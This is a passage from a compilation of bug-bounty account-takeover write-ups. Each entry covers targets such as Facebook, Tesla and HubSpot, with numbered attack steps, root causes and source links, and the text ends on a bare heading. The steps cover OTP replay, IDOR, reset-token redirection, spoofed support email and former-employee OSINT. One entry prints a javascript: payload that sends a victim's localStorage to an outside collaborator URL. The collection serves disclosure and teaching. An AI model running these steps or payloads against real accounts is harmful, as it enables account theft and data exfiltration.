4. Cognito's Lambda trigger never checks that the ANSWER belongs to USERNAME, so it returns `AuthenticationResult` with the victim's AccessToken, IdToken and RefreshToken.
Root cause: The custom-auth Lambda validates that the supplied token is valid but not that it belongs to the username being authenticated, so any user's session can be answered with another user's token.

> Source: https://medium.com/@iknowhatodo/fall-account-takeover-via-amazon-cognito-misconfiguration-ba5975b06c24

---

## Eight account-takeover methods to fire at any auth flow

**Target:** Multiple targets (methodology from real findings)

**Severity/Bounty:** Not stated

1. Unicode normalisation: register `vićtim@gmail.com` when the victim is `victim@gmail.com`; if the backend normalises later, both map to one account - reset the password and take it over.
2. Email-confirmation swap: register with the victim's address, then trigger a confirmation to an address you control via a parameter (`email=`, `new_email=`) and confirm the victim's account.
3. Reusable reset token: replay the reset link after use; hunt extra links with gau/wayback/urlscan.
4. Pre-account takeover: sign up with the victim's email, wait for them to sign up via OAuth, then log in with the password you set.
5. CORS misconfiguration: find an API endpoint returning tokens/session/secret with a reflected Origin and exfiltrate it.
6. CSRF to ATO: if profile email change has no token, forge the request from the victim's browser.
7. Response manipulation: flip `success:false` to `true` or drop the 2FA flag in the response.
8. Host-header/`X-Forwarded-Host` poisoning of the reset link so the token is delivered to your domain.
Root cause: Each method abuses a different place where the identity binding is done client-side or in the wrong order - email ownership is assumed rather than proven, and tokens are not bound to a single use.

> Source: https://0xmaruf.medium.com/firing-8-account-takeover-methods-77e892099050

---

## Support-ticket trick: spoofed email deletes or takes over any account

**Target:** Bug bounty program (redacted) - support@redacted.com

**Severity/Bounty:** Not stated

1. Read the support docs: account deletion is handled by emailing `support@redacted.com`.
2. With verification: the agent only checks that the sender matches the address being deleted - send a spoofed mail from `attacker@gmail.com` (emkei.cz) asking to delete `attacker@gmail.com`; the helpdesk never checks SPF, so the ticket is created.
3. Without verification: mail from any address asking to delete `victim@gmail.com` - the account is deactivated in two days.
4. Unauthenticated contact forms: submit on behalf of the victim's email for the same effect.
5. Escalate the deletion primitive into takeover by requesting an email change instead of deletion.
Root cause: Support actions are authorised by the From: header of an unauthenticated email, with no SPF/DKIM check, no ticket-to-session binding and no confirmation to the account owner.

> Source: https://mechboy.medium.com/support-supports-a-hacker-be9931104923

---

## OTP bypass by replaying your own verified OTP against a victim's phone number

**Target:** Well-known website (phone + OTP login)

**Severity/Bounty:** Not stated

1. Register with your own phone number and request the OTP; submit the correct OTP while intercepting the verification request in Burp.
2. Send the successful verify request to Repeater and keep the exact request and its response.
3. Log out, enter the victim's phone number on the login page, request an OTP for it (you never need to receive it), and intercept that verify request.
4. Replace the victim's verify request with the saved request that succeeded for your own number - or simply change the phone parameter in the saved request to the victim's number - and send it.
5. The server accepts it and returns a session for the victim's account.
Root cause: The OTP verification state is stored per session/request and the phone number is taken from the client, so a successful verification for one number is not bound to that number and can be replayed for another.

> Source: https://medium.com/@RajneeshKarya/how-i-bypass-the-otp-of-a-well-known-website-520669e34472

---

## GitHub dork for `Password` in a company repo led to dev/staging account takeover (P1)

**Target:** example.com (public GitHub repo)

**Severity/Bounty:** P1 (critical)

1. GitHub-code dork the target domain: search `example.com "Password"` (and variants with `api_key`, `secret`, `token`).
2. A commit in a public repo contains `config/Setups/Premium_Update.ts` with base64-encoded credentials for `qa.staging.example.com`.
3. Decode the base64 to get the username and password, and log in to the staging/dev environment.
4. The repo also contains internal API tokens and the organisation's AWS credentials; log in as the developer/site-owner account to demonstrate full takeover.
5. Report the leaked secrets, the repo URL/commit and the login proof; severity P1.
Root cause: Live production-adjacent credentials were committed to a public repository in base64 (an encoding, not encryption), and the same secret set was reused across staging and internal APIs.

> Source: https://medium.com/@awezkagdi.ak/sensitive-data-exposure-through-github-leads-to-dev-team-accounts-compromise-6da0d9942744

---

## Staging signup with the victim's email and the attacker's phone number logged into the victim's production account

**Target:** Magma.com (redacted) - staging.Magma.com

**Severity/Bounty:** Not stated

1. Enumerate subdomains and find `staging.<target>` - an exact replica of the production site, including its login/signup flow.
2. The signup is email-first: enter an email; if it exists you are asked for the password, if not you continue to phone + OTP verification.
3. Enter the victim's email on the staging signup - it is treated as unregistered because the staging email store is separate.
4. Complete the flow with the attacker's own phone number and the OTP received on it.
5. The session issued is for the victim's account in the shared production user store - full account takeover from just the victim's email address.
Root cause: The staging front-end keeps a separate email registry but writes phone-verified identities into the shared production account store, so verifying any phone against an unregistered-in-staging email authenticates as the production account with that email.

> Source: https://medium.com/@nireshpandian19/my-first-account-takeover-fd5570f09c0a

---

## IDOR bypass with `../` in the URL path: adding your email to any account ($2,500)

**Target:** SaaS program (redacted.com) - organizations/members

**Severity/Bounty:** USD 2,500

1. Create an organization and add a member. Two flows exist: invite by email, or create a 'Demo user' (name only) then add an email via `POST /<orgID>/addEmail/<DemoUserID>/`.
2. Capture that request; changing `<DemoUserID>` to another member's UserID returns `403 {"message":"You don't have access to this."}`.
3. Bypass the ownership check with path traversal in the URL: `POST /<orgID>/addEmail/<DemoUserID>/../<VictimUserID>/`.
4. The server resolves the path, ends at the victim's user object, and skips the authorisation check that the direct form enforces - your email is added to the victim's account.
5. Trigger a password reset to your newly added address and take over the account; paid $2,500.
Root cause: The authorisation check runs on the literal URL path while the object lookup happens after path normalisation, so `../` moves the request to another user's object without re-checking ownership.

> Source: https://gonzxph.medium.com/account-takeover-worth-of-2500-e643661f94e9

---

## HTML upload plus same-origin iframe beat a per-request CSRF token and gave ATO

**Target:** Indonesian government site (target.go.id subdomain)

**Severity/Bounty:** Not stated

1. Register (KTP number, address, name, phone, email); the name is reflected on a pre-verification page (self-XSS only).
2. On the profile page, the photo upload renames files by signature - `.php` is stripped, but `.html` is accepted and served from the same origin.
3. Upload an HTML file and confirm JavaScript runs in the site's origin; the profile page carries a per-request XSRF token in the HTML.
4. Because the uploaded file is same-origin (same protocol/domain/port), an iframe can read the profile page's DOM and extract the CSRF token.
5. Ship HTML that loads the profile in an iframe, reads the token, and issues the change-password request with the victim's session.
6. Send the uploaded-file URL to the victim; their password is changed to yours - account takeover.
Root cause: User-uploaded HTML is served from the application origin, so it can read same-origin pages in an iframe and steal the CSRF token, defeating the per-request token defence.

> Source: https://medium.com/@anonhq46/html-file-upload-lead-to-a-t-o-in-indonesian-government-site-b5451592bbe7

---

## Invitation token leaked in the API response let the attacker accept the victim's invite ($150)

**Target:** Private program (redacted) - multi-tenant invite flow

**Severity/Bounty:** USD 150

1. As tenant admin, invite a victim email and intercept the request; switch Burp to intercept the *response* as well.
2. The response body contains the invitation token/URL that is supposed to be emailed only to the victim.
3. Open that URL yourself, choose "accept", and enter an email you control (a Temp Mail address) instead of the invited one.
4. The confirmation code goes to your address; enter it and the invitation is accepted - you are now a member of the tenant with the victim's intended access.
5. Report the token leak (server returns the invite secret to the inviter's client) plus the missing binding between the invited email and the accepting email.
Root cause: The invite token is returned in the API response and the acceptance step does not verify that the accepting address matches the invited address, so the inviter can claim the invite with their own mailbox.

> Source: https://shahjerry33.medium.com/account-takeover-inside-the-tenant-6101a3cafbee

---

## OTP delivered in a cookie: login as any account from its phone number

**Target:** E-commerce site (bug bounty, redacted)

**Severity/Bounty:** Not stated

1. Register an account and note that login can be done with a password or with an OTP sent to the phone number.
2. Choose OTP login, submit a phone number, and inspect the response cookies - a new cookie `otpcookies` contains the OTP value itself.
3. Read the OTP from the cookie and complete the login.
4. Because the OTP is client-side, enter any victim's phone number, take the OTP from the cookie, and log in as them - account takeover from a phone number alone.
5. Registration also does not verify the phone or email, so accounts can be created with non-existent identities.
6. Report the OTP disclosure in a cookie (and the missing verification).
Root cause: The server places the one-time password in a client-readable cookie instead of delivering it only out-of-band, so the OTP check is self-defeating.

> Source: https://ag3n7.medium.com/otp-leaking-through-cookie-leads-to-account-takeover-4fb96f255e2f

---

## Facebook sign-in flow trusted the client-supplied email and returned the victim's cookies

**Target:** Private program (redacted) - 'Sign in with Facebook'

**Severity/Bounty:** Not stated

1. Test the social-login buttons that most hunters skip: start "Sign in with Facebook" and capture the callback request.
2. The request carries the profile data (`email`, name, picture) and the server trusts it to identify the account.
3. Change the `email` parameter to a second account's address and resend.
4. The response now contains the other account's name, id and email - and sets the session cookies for that account.
5. Replay those cookies and you are logged in as the victim: account takeover from an email address alone.
6. Report: the social-login handler uses client-provided profile data as the identity assertion instead of validating the provider's token.
Root cause: The Facebook-login callback trusts the email/profile fields posted by the client rather than the verified provider token, so swapping the email authenticates as any user.

> Source: https://medium.com/@NiGHt.Hunter.101/account-takeover-without-user-interaction-on-sign-with-facebook-flow-e58bf47cb2b7

---

## Password-reset request let the client choose the recipient: reset anyone's password

**Target:** Private program (redacted) - company mailing service

**Severity/Bounty:** Not stated

1. Open the reset-password page, enter the victim's email and intercept the request.
2. The body is a mail envelope: `{"mailID":"<uuid>","to":["attacker@gmail.com"],"customData":{"email":"attacker@gmail.com","email_lang":"ar"}}`.
3. Each reset generates a new `mailID`, but the recipient list (`to`) and `customData.email` come from the client.
4. Replace `to`/`customData.email` with your own address and send; the reset token for the victim's account arrives in your inbox.
5. Open the link and set a new password - account takeover from the victim's email address.
6. Report: the server must derive the recipient from the account record, never from the request body.
Root cause: The password-reset mail is composed from client-supplied recipient fields, so an attacker can redirect the victim's reset token to their own mailbox.

> Source: https://medium.com/@NiGHt.Hunter.101/account-takeover-without-user-interaction-via-the-mail-server-45d4f2e0eda7

---

## 0-click Facebook account takeover and 2FA bypass via GraphQL contact-point mutations ($3000)

**Target:** Facebook (Meta) - GraphQL recover/account flows

**Severity/Bounty:** USD 3000 (ATO) + bounty for the 2FA bypass

1. Study `https://www.facebook.com/recover/account/` and capture the GraphQL calls; one mutation confirms a new contact point (email) without proving ownership:
   `...&variables={"input":{"client_mutation_id":"7","actor_id":"","contactPoint":"youremail@x.com","cuid":""}}&server_timestamps=true&doc_id=7719778831396560`
2. Because the email is set before ownership is verified, the recovery flow treats an attacker email as the account's contact - zero-click takeover once the victim follows a normal reset link.
3. Second bug, on the Android app's phone recovery flow: `POST /recover_accounts` returns flags such as `is_shared_phone_no_signal:false`.
4. Flip the flags to true in the intercepted response/request; the next call `POST /cuid_<cuid>/recovery_codes` now accepts a `shared_phone_number` parameter.
5. Put the *victim's* phone in `shared_phone_number`, keep your own CUID, and request the code - the same 8-digit OTP is delivered to your phone.
6. Submit the OTP against the victim's CUID: `POST /cuid_<victim_cuid>` with `code=<otp>&new_password=<pw>` - password reset on the victim account (2FA bypassed because the OTP is bound to the shared phone, not the account).
7. Report both flows with the mutation documents and the OTP replay.
Root cause: The recovery GraphQL mutations trust client-supplied contact points and shared-phone flags, so an attacker can bind their own email/phone to a victim account and receive that account's recovery OTP.

> Source: https://medium.com/@yaala/account-takeover-and-two-factor-authentication-bypass-de56ed41d7f9

---

## AWS Cognito case-insensitive email aliasing allowed account takeover (critical, EUR xxxx)

**Target:** Private program using AWS Cognito user pools + execute-api

**Severity/Bounty:** Critical (EUR xxxx)

1. Recon identifies AWS Cognito as the identity provider; the API is `execute-api` and keys data by email.
2. Get an access token for your own account and inspect it: `aws cognito-idp get-user --region $REGION --access-token $TOKEN`, and decode it in jwt.io.
3. Create two accounts, attacker@ and victim@, then try to change the attacker's email to the victim's: `aws cognito-idp update-user-attributes --user-attributes Name=email,Value=victim@tld.me`.
4. Cognito rejects it with `AliasExistsException` - the alias is taken.
5. Exploit case-insensitivity: change the attacker email to `VICTIM@tld.me` (different case). Cognito accepts it because the alias comparison is case-insensitive, but the stored value differs.
6. The old access token still carries the attacker email, so mint a fresh one with the refresh token:
   `aws cognito-idp initiate-auth --auth-flow REFRESH_TOKEN_AUTH --client-id $CLIENT_ID --auth-parameters REFRESH_TOKEN=$REFRESH_TOKEN`
7. The new token's `email` claim is now the victim's address; the API looks users up by that claim, so it returns the victim's data. Report the alias/case mismatch and the token refresh path.
Root cause: Cognito treats email aliases case-insensitively when checking uniqueness but stores the supplied casing, and the application authorises on the token's email claim, so an attacker can register the victim's address in a different case and obtain tokens that resolve to the victim.

> Source: https://medium.com/@mukundbhuva/account-takeover-due-to-cognito-misconfiguration-earns-me-xxxx-3a7b8bb9a619

---

## XSS to account takeover by harvesting the reflected CSRF token and posting a profile update

**Target:** Private program (redacted) - profile settings

**Severity/Bounty:** Not stated (duplicate XSS, ATO chained)

1. A hidden parameter reflects input; a simple `<script>` filter is bypassed with case mixing: `<ScRiPt>`. That alone is a duplicate - escalate instead of reporting.
2. Inspect the profile settings page: the anti-CSRF token is printed into the page source on every visit to `/xx/profile/edit`.
3. With XSS, fetch `/xx/profile/edit`, parse out the CSRF token, then `POST /xx/profile/update` with the token, `email=<attacker>` and `country=<x>` - the victim's email becomes yours, so a password reset completes the takeover.
4. The inline payload is blocked by a word filter, so host the logic in an external JS file and load it with a script tag; the filter only inspects the inline body.
5. Two functions: `changeEmail()` does the GET and `handleResponse()` extracts the token from the response text and fires the POST with the right headers.
6. Report the chain: reflected XSS -> CSRF-token read -> email change -> ATO.
Root cause: The anti-CSRF token is reflected into a page readable by injected JavaScript, so XSS defeats the CSRF protection it was meant to provide, and the profile-update endpoint changes the account email without re-authentication.

> Source: https://medium.com/@nakah_/an-amazing-way-to-turn-a-xss-into-an-ato-40bc92772195

---

## Password-change endpoint that only checked for a JWT's presence let any user reset any account

**Target:** University lab portal (redacted)

**Severity/Bounty:** Not stated

1. Log in with your own account and walk the dashboard; the settings page exposes username, registration number, department, email, phone and a change-password form.
2. Intercept the password-change request. The header carries `Authorization: Bearer <JWT>`, but the password-change handler does not use it.
3. Decode the JWT and tamper with its claims; the request still succeeds - the server only checks that a JWT is present, never that it is valid or that it belongs to the username in the body.
4. Strip parameters down to the minimum the endpoint needs: `username`, `password`, and `key`.
5. The `key` value is a static string (`john`) identical for every request - a hardcoded shared secret.
6. Change `username` to another user's (a friend's account) and submit: `200 OK`, and the victim's password is now set by the attacker - horizontal privilege escalation to full account takeover.
7. Report the missing token validation plus the static key.
Root cause: The password-change endpoint authorises on the mere presence of a JWT and a hardcoded static key instead of validating the token's signature and matching its subject to the target username.

> Source: https://sharanthehunter.medium.com/how-i-hacked-my-universitys-lab-portal-and-gained-access-to-all-accounts-fed7e090ba84

---

## Team-invite feature allowed adding an admin without consent, then changing their email to take over the account ($1000)

**Target:** IT-consulting SaaS (app.target.com) - team member management

**Severity/Bounty:** USD 1000

1. The app has teams with roles (owner, admin, user). Enumerate the team-member feature and its API.
2. Flaw 1: an owner can add any account to their team *without the invitee confirming* - the invitation is silently accepted server-side.
3. Flaw 2: an owner can edit any member's account data, including their email address.
4. Find a privileged account to target (search users by email; `admin@target.com` exists).
5. Add `admin@target.com` to your team, then edit their email to your own address.
6. Trigger a password reset for that account - the mail arrives at your inbox, so set a new password and log in as the platform admin.
7. Report both logic flaws with the takeover video ($1000).
Root cause: Team membership is granted without the invitee's consent and the owner role can rewrite a member's email, so an attacker can claim a privileged account and complete the takeover with a normal password reset.

> Source: https://andika-here.medium.com/how-i-earned-1000-from-business-logic-vulnerability-account-takeover-f03547950c82

---

## AWS Cognito ForceAliasCreation let a new signup steal another user's custom:userId (banking app)

**Target:** HackerOne banking program - AWS Cognito user pool

**Severity/Bounty:** High (severity downgraded: UUID userId)

1. Registration asks for username, password, email and a `custom:userId` attribute that the app itself adds; that value is the app-internal user id.
2. Complete the signup and confirm the OTP to see the normal flow.
3. Repeat the registration, but set `custom:userId` to a victim's UUID and send `ForceAliasCreation: true` in the sign-up/confirm request.
4. Cognito honours the flag and moves the alias to the new user - the victim's `custom:userId` is reassigned, and the app authorises on that attribute, so the new account inherits the victim's identity.
5. Log in with the new account and confirm you land in the victim's profile/data.
6. Severity is capped by the UUID being unguessable (you need the victim's id from another leak or from a shared org), but any exposed userId turns it into full ATO.
7. Report: never accept client-supplied `custom:*` identity attributes, and never allow `ForceAliasCreation` from a public sign-up.
Root cause: The sign-up path lets the client set `custom:userId` and pass `ForceAliasCreation`, so Cognito reassigns an existing user's alias to the attacker's new account and the app treats it as the victim.

> Source: https://medium.com/@_deshine_/account-take-over-due-to-aws-cognito-misconfiguration-7b092c667ee3

---

## Scopely 'Sign in with Google': client-generated preregId let anyone fetch another user's auth token

**Target:** Scopely (HackerOne) - Google OAuth login flow

**Severity/Bounty:** Not stated

1. Test the authentication flow first, even when there is no registration - here login is Google OAuth only.
2. Read the front-end JS (`AuthService.js`, `TeamworkApi.js`). `loginWithGoogle` generates a `preregId` (UUIDv4) in the browser, then `finishLogin` exchanges it for an auth token: `GET /user/fullfilledAuthToken/{preregId}`.
3. Because the id is client-generated and not bound to the Google identity, the exchange endpoint is an unauthenticated object reference to a user's session.
4. Obtain a victim's `preregId`: it is a UUIDv4 returned/used client-side, so look for it in shared links, logs, analytics, support tickets or the app's own responses - or observe it for your own account and check whether the endpoint accepts ids you did not create.
5. Call `/user/fullfilledAuthToken/<victim-preregId>` - the response contains the victim's AuthToken.
6. Set the token and you are logged in as the victim - full account takeover via the broken OAuth completion step.
7. Report the client-side session identifier plus the token-exchange endpoint.
Root cause: The OAuth completion endpoint exchanges a client-generated preregId for a full auth token without binding it to the authenticated Google identity, so knowing another user's id yields their session.

> Source: https://ph-hitachi.medium.com/how-i-hacked-scopely-using-sign-in-with-google-298a9c166ad

---

## Dell account takeover: two simultaneous reset requests got the same reset token

**Target:** Dell Inc - subdomain with a signup/login page

**Severity/Bounty:** Not stated (accepted)

1. Subdomain-enumerate the target and filter for hosts with a self-service signup/login - those are the ones with their own reset logic.
2. Register two accounts and walk every function; the last one to test is always password reset.
3. Request a reset for your own address and intercept the request in Burp - do NOT forward it.
4. Send the same request to Repeater and change the `email` parameter to the victim's address.
5. Now send both requests at the same time (intercept + Repeater), so the server generates the token for both in the same window.
6. The victim's mail and your mail receive the *same* reset token - the token is generated from shared state, not per request.
7. Use the token to set the victim's password and take the account over.
8. Report as a race condition on token generation: the endpoint has no rate limit, no captcha and no per-request nonce.
Root cause: The reset-token generator is not atomic per request, so two concurrent requests (one for the attacker, one for the victim) receive the identical token, letting the attacker complete the victim's reset.

> Source: https://medium.com/@2os5/easy-account-takeover-on-dell-subdomain-6297460741fd

---

## HubSpot full account takeover via a hidden `href` parameter in the magic-link reset request

**Target:** HubSpot (growanz.hubspot.com) - forgot registration number / magic link

**Severity/Bounty:** Not stated (bounty)

1. The login is passwordless: "Forgot registration number" emails a magic link `https://growanz.hubspot.com/login?registration=$RegesNum&email=$to`.
2. Test the obvious first: `email` SQLi (nothing), `Host:` swap (nothing), `X-Forwarded-Host` (nothing), plus host-validation bypasses (`target.hubspot.com.attacker.com`, `targetXhubspot.com`, `attacker.com/%23@target...`) - all blocked, so the mail is built from a fixed host.
3. Then test header injection through `email`: HPP chains with `,`/`;`/space separators, arrays (`{"email":["victim@x","attacker@x"]}`), and `\r\n` + `cc:`/`bcc:` - the mail() wrapper rejects all of them with "invalid address".
4. Run Arjun, get nothing. Do not trust the tool: Arjun appends a 4-digit value to each parameter, so the server always answers "invalid value for email" and the length-based detection never fires.
5. Brute-force the parameters manually with a poison value: for each wordlist parameter send `"param":"param'!@#$%^&*)(?><"` and watch for a different error - one parameter, `href`, was accepted.
6. Put a Burp Collaborator URL in `href` and request a reset for your own address: the magic-link mail now points the link at the collaborator (the `href` is used to build the anchor).
7. Request the reset for the victim's address with the collaborator in `href`; when the victim clicks, the credentials in the link hit your listener - full account takeover.
Root cause: The passwordless-login endpoint accepts an undocumented `href` parameter that overrides the base URL of the emailed magic link, so the attacker's host receives the victim's login credentials.

> Source: https://omar0x01.medium.com/hubspot-full-account-takeover-in-bug-bounty-4e2047914ab5

---

## Three account-takeover paths in one SaaS signup flow: token from email only, and subdomain collisions

**Target:** SaaS application (redacted) - multi-tenant signup with per-tenant subdomains

**Severity/Bounty:** Not stated

1. Map the onboarding flow: `POST` to the portal with `community_params` (`name`, `slug`, `c_id`, `client_time_zone`) plus user fields, and the response returns a `login_token`.
2. Attack (i) - keep testing the registration request with a second account and compare the response fields; the `login_token` is issued before any email verification.
3. Attack (ii) - the real bug: the `login_token` is generated from the **email only**, not from the tenant/subdomain. Register/onboard with the *victim's* email on your own subdomain, take the returned `login_token`, and load `https://victim.application.com/admin/login?login_token=<token>` - you are logged in as the victim.
4. Attack (iii) - system conflict: the app reserves names like `login` and `portal` for its own infrastructure (`login.application.com`, `portal.application.com`), but the registration flow does not block claiming them.
5. Register a tenant with the slug `login` and the platform's own auth host starts resolving to your tenant - the app's login entry point is now attacker-controlled (phishing / DoS of every tenant).
6. Report each path separately with the impact: token minted from a non-unique identifier, and a reserved-namespace collision in the multi-tenant router.
Root cause: The login token is derived only from the user's email (no tenant or organization binding) and the tenant-slug namespace does not reserve the platform's own hostnames, giving account takeover and platform-host hijacking.

> Source: https://systemweakness.com/unlocking-the-power-of-observation-how-experienced-hackers-stand-out-in-a-sea-of-amateurs-aeb8e73174e0

---

## SSO login-without-password: swapping the username on the account-selection request took over any account

**Target:** Redacted bug bounty target - SSO with passwordless login

**Severity/Bounty:** Not stated

1. The site allows several accounts to share one email because the SSO keys on username, not email. Create two accounts (`attacker1`, `attacker2`) with the same email.
2. Use "Login without password", enter that email, receive the OTP and submit it.
3. Because two accounts share the email, the app now shows an account-selection page (with a single account it skips straight to the session, so this step needs the second account).
4. Intercept the selection request: `POST /api/sso/login-without-password/auth` with body `{"track":...,"action":"login-without-password","code":"<OTP>","token":"...","username":"attacker1"}`.
5. Change `username` to the victim's username and forward.
6. The SSO issues a session for the victim's account - the OTP proved control of the *email*, but the `username` decided *which* account to log into.
7. Report the missing binding between the verified email/OTP and the account being selected.
Root cause: The passwordless SSO flow verifies the OTP against the email but then trusts the client-supplied username to choose the account, so any user who controls an email can log into any account sharing it.

> Source: https://aidilarf.medium.com/bypassing-sso-authentication-from-the-login-without-password-feature-lead-to-account-takeover-d2322a33a208

---

## Password reset token swap: changing the email parameter in the reset request reset the victim's password

**Target:** Indonesian startup (call-center services) - password reset

**Severity/Bounty:** Not stated (paid)

1. Start with the login page for low-hanging fruit (no rate limit, open redirect) - nothing there, so move to password reset.
2. Request a reset for your own account, open the mailed link, and turn on interception *before* submitting the new password.
3. Read the request: `_token=...&token=<uuid>&email=<your-email>&member_password=&member_password_confirmation=`.
4. Change only the `email` parameter to the victim's address, keep your own `token`/`_token`, and submit with a new password.
5. The server answers 302 "reset successful" - the token is not bound to the email it was issued for.
6. Log in to the victim's account with the new password to confirm takeover.
7. Report the missing binding between reset token and account/email, and the fact that the email parameter is trusted at submission time.
Root cause: The reset-submission handler reads the target account from the client-supplied email parameter instead of from the reset token, so a token issued for the attacker's account resets the victim's password.

> Source: https://systemweakness.com/let-me-takeover-your-account-dbfdf1eed268

---

## Passwordless invite links archived by the Wayback Machine: account takeover by clicking someone else's magic link

**Target:** AEROMeET (IWCON 2.0 event platform)

**Severity/Bounty:** Swag (impact estimated $5,000+)

1. Receive an invite email whose link auto-authenticates you and only asks to pick a username - there is no signup, so the link itself is the credential.
2. Note the host that serves the link: it is a SendGrid email-delivery domain, and the product uses it for every invite.
3. Put that host into the Wayback Machine (or run `gau` on it) - archived URLs include other users' auto-login links.
4. Open one archived link and you land authenticated as that user: no password, no MFA, no expiry check.
5. Repeat against the other SendGrid domains the product uses; the same pattern works there ("IDOR combos on the AEROMEET SendGrid server").
6. Stop after a handful of accounts, redact the identities and report the root cause: passwordless magic links that never expire and are indexed by archives.
7. Reported through the vendor's new bug-bounty platform; fixed, paid in swag.
Root cause: Invite emails carry passwordless auto-login links that never expire and are archived/indexed by third parties, so anyone who finds an old link is authenticated as its recipient.

> Source: https://debprasadbanerjee502.medium.com/easiest-full-account-takeover-technique-got-me-a-swag-7e66da71b97e

---

## Numeric mobile-verification tokens: incrementing the token leaked other users' PII, and a client-trusted OTP result completed a mass takeover

**Target:** Multi-tenant site with username.xyz.com subdomains (redacted)

**Severity/Bounty:** Critical (three chained issues)

1. Register an account; the site creates `<username>.xyz.com` for your profile. Saving a mobile number sends an email link `<username>.xyz.com/?token=<integer>`.
2. Increment and decrement the integer token. Most values return 404, but some load another user's verification page - the token is predictable and has no per-user binding.
3. The page shows that user's name, email, subdomain and phone number, with a "verify mobile" button. Press it: an OTP is sent to the victim's number.
4. You cannot read the OTP, so intercept the OTP-verification response and change it to the success shape. The client then routes to "set a new password", and the server accepts the new password for that account.
5. Log in with the victim's email/username and the new password. Repeat across several accounts, including suspended ones (reactivate them by generating a help-centre ticket).
6. Chain: PII disclosure (token IDOR) + OTP bypass + password set = mass account takeover with no user interaction.
7. Report all three issues separately and as a chain; the sequential token is the entry point.
Root cause: Mobile-verification tokens are sequential integers with no per-user binding, and the OTP result is trusted from the client, so enumerating a token reveals PII and lets an attacker drive the reset flow through to a password change.

> Source: https://princej-76.medium.com/how-i-chained-multiple-high-impact-vulnearbilities-to-create-a-critical-one-476950a3bb9f

---

## Post-account takeover at Tesla: registering on the external IdP with a former employee's email logged into internal tools

**Target:** Tesla (auth.tesla.com external IdP vs sso.tesla.com internal IdP; Tesla Retail Tool)

**Severity/Bounty:** Not stated (bounty awarded)

1. Map the two identity providers: `auth.tesla.com` for external users and `sso.tesla.com` for employees. The public IdP lets you register with `@tesla.com` and `@teslamotors.com` addresses and performs no email validation, so you can create an account with an address you do not own.
2. Registering a *current* employee address stalls (the app answers that the address is taken), so invert the idea: target addresses that no longer exist on the internal IdP - former employees.
3. Build the target list with OSINT: `site:linkedin.com inurl:/in "field systems" "tesla motors" -intitle:tesla -inurl:posts` surfaces former staff whose roles would have carried internal tool access; extrapolate the `@tesla.com` address.
4. Register those addresses on `auth.tesla.com`. The resulting JWT carries the email address as the identity.
5. Use the account against an app that authorizes on that email alone. The Tesla Retail Tool kept a manually maintained user list, and it never checked which IdP issued the token - so the former employee's still-assigned privileges applied.
6. Result: access to confidential IT and business data - network circuit info, local device and ISP/utility logins, financial details, lease terms, floor plans and photos of restricted areas - as a departed employee, on multiple addresses.
7. Report cross-IdP identity confusion: authorization must bind to the token issuer, not just the email claim, and departed-staff assignments must be reconciled.
Root cause: A downstream application authorized users solely by the email address carried in the JWT and never verified which identity provider issued it, so an account created on the public IdP with a former employee's address inherited that employee's internal privileges.

> Source: https://medium.com/@evan.connelly/post-account-takeover-account-takeover-of-internal-tesla-accounts-bc720603e67d

---

## Copy-reset-password-link returned any user's reset URL by userid, and the frontend error still meant the password changed

**Target:** Video learning platform with team/org management (redacted)

**Severity/Bounty:** Bounty paid per tier (amount not stated)

1. In the team-management UI, invite a user and press "copy reset password link"; Burp the call. It is `GET /json/reply/GetResetPasswordLinkRequest?userid=<id>` and the server returns the reset URL in the response body - unlike the normal reset endpoint, which only says "email sent".
2. Userids are sequential and exposed by public profile links, so collect a few invited and non-invited ones.
3. Swap `userid` to a non-invited user or admin and resend: the server returns their reset link with no authorization check - an IDOR inside a privileged feature.
4. Open the link and set a new password. The frontend shows an error, so verify owner-side: log in with the old password (fails) and with the new one (succeeds) - the backend applied the change all along.
5. Escalate the proof with a high-profile account (the organisation's blog account) and report the endpoint, the id swap and the owner-side verification.
6. Takeaway: revalidate every error with a fresh login before moving on, and treat any endpoint that returns secrets in the response as an IDOR candidate.
Root cause: The reset-link lookup endpoint trusted a client-supplied userid and returned the reset URL without checking that the caller managed that user, and the password change was persisted even when the UI reported an error.

> Source: https://infosecwriteups.com/forging-a-path-to-account-takeover-copy-password-reset-link-vulnerability-worth-4ad1f9ae03be

---

## NFT marketplace: javascript: stored XSS in profile links plus an address-keyed IDOR chained to steal the wallet signature

**Target:** NFT marketplace (redacted)

**Severity/Bounty:** Critical chain (amount not stated)

1. Map the profile-update request: `POST` with `account_address`, `signer` and `signature` - the wallet address is the object key, `signature` is the auth material used to validate every request.
2. Stored XSS: save `javascript:alert(document.domain)` as the Instagram/Twitter profile link and click the icon on your own profile - it executes, so the field has no scheme validation.
3. IDOR: create two wallet accounts, send the attacker's profile update with `account_address` replaced by the victim's wallet, keeping your own `signer`/`signature`. The write lands on the victim's profile (email, socials, bio).
4. The signature lives in `localStorage` (no cookies), so a stolen signature authorises arbitrary authenticated actions: sell, transfer, delete art.
5. Chain: use the IDOR write to set the victim's social link to `javascript:token=JSON.stringify(localStorage),url='https://<collab>/'+token,fetch(url)`, then wait for the victim or any profile visitor to click the icon.
6. Replay the stolen signature from your own client against the marketplace API and perform the victim's actions - full account takeover.
7. Report as one chain: the XSS payload, the IDOR request pair (own vs victim address) and the exfiltrated signature used on a real endpoint.
Root cause: The profile update authorised on a client-supplied signature without binding it to `account_address`, so any user could write another wallet's profile, and the social-link fields accepted `javascript:` URIs that executed in visitors' browsers where the auth signature was stored.

> Source: https://medium.com/@pratiky054/account-takeover-unraveling-idor-stored-xss-flaws-in-an-nft-marketplace-158679660fa7

---

## Two hidden JS endpoints: cache a password for any email, then write it into that account

**Target:** Jobseeker platform (private H1 program)

**Severity/Bounty:** Not stated (private program)

1. Registration is email-OTP only, so read the front-end bundles: grep for `password`, `cache`, `save`, `reset` and look for functions the UI never calls.
2. Found `saveJobseekerPasswordInCache(email, password, ...)` and `saveJobseekerPasswordInDatabase(...)` - leftovers from an older signup flow.
3. Replicate the request shape from the bundle's `doFetchRequest`. Step 1: POST the victim's email and your chosen password to the cache endpoint. Nothing visible changes.
4. Step 2: POST the same email to `saveJobseekerPasswordInDatabase`. The response reads "PASSWORD HAS CHANGED SUCCESSFULLY" for an account that is not yours.
5. Log in as the victim with the password you set - full ATO knowing only an email address.
6. Report both endpoints and the two-request sequence; grep every JS bundle for write functions with `InCache`/`InDatabase`/`Internal` suffixes and replay them in order.
Root cause: Two legacy signup-flow endpoints stayed deployed without authentication: one cached an arbitrary password for an email and the second persisted it to the account, so anyone could set any user's password knowing only their email.

> Source: https://medium.com/@omarahmed_13016/account-takeover-hidden-in-javascript-files-3a7e3773304

---

## A leaked user_id plus an email-preview endpoint delivered the victim's password-reset mail to the attacker's inbox

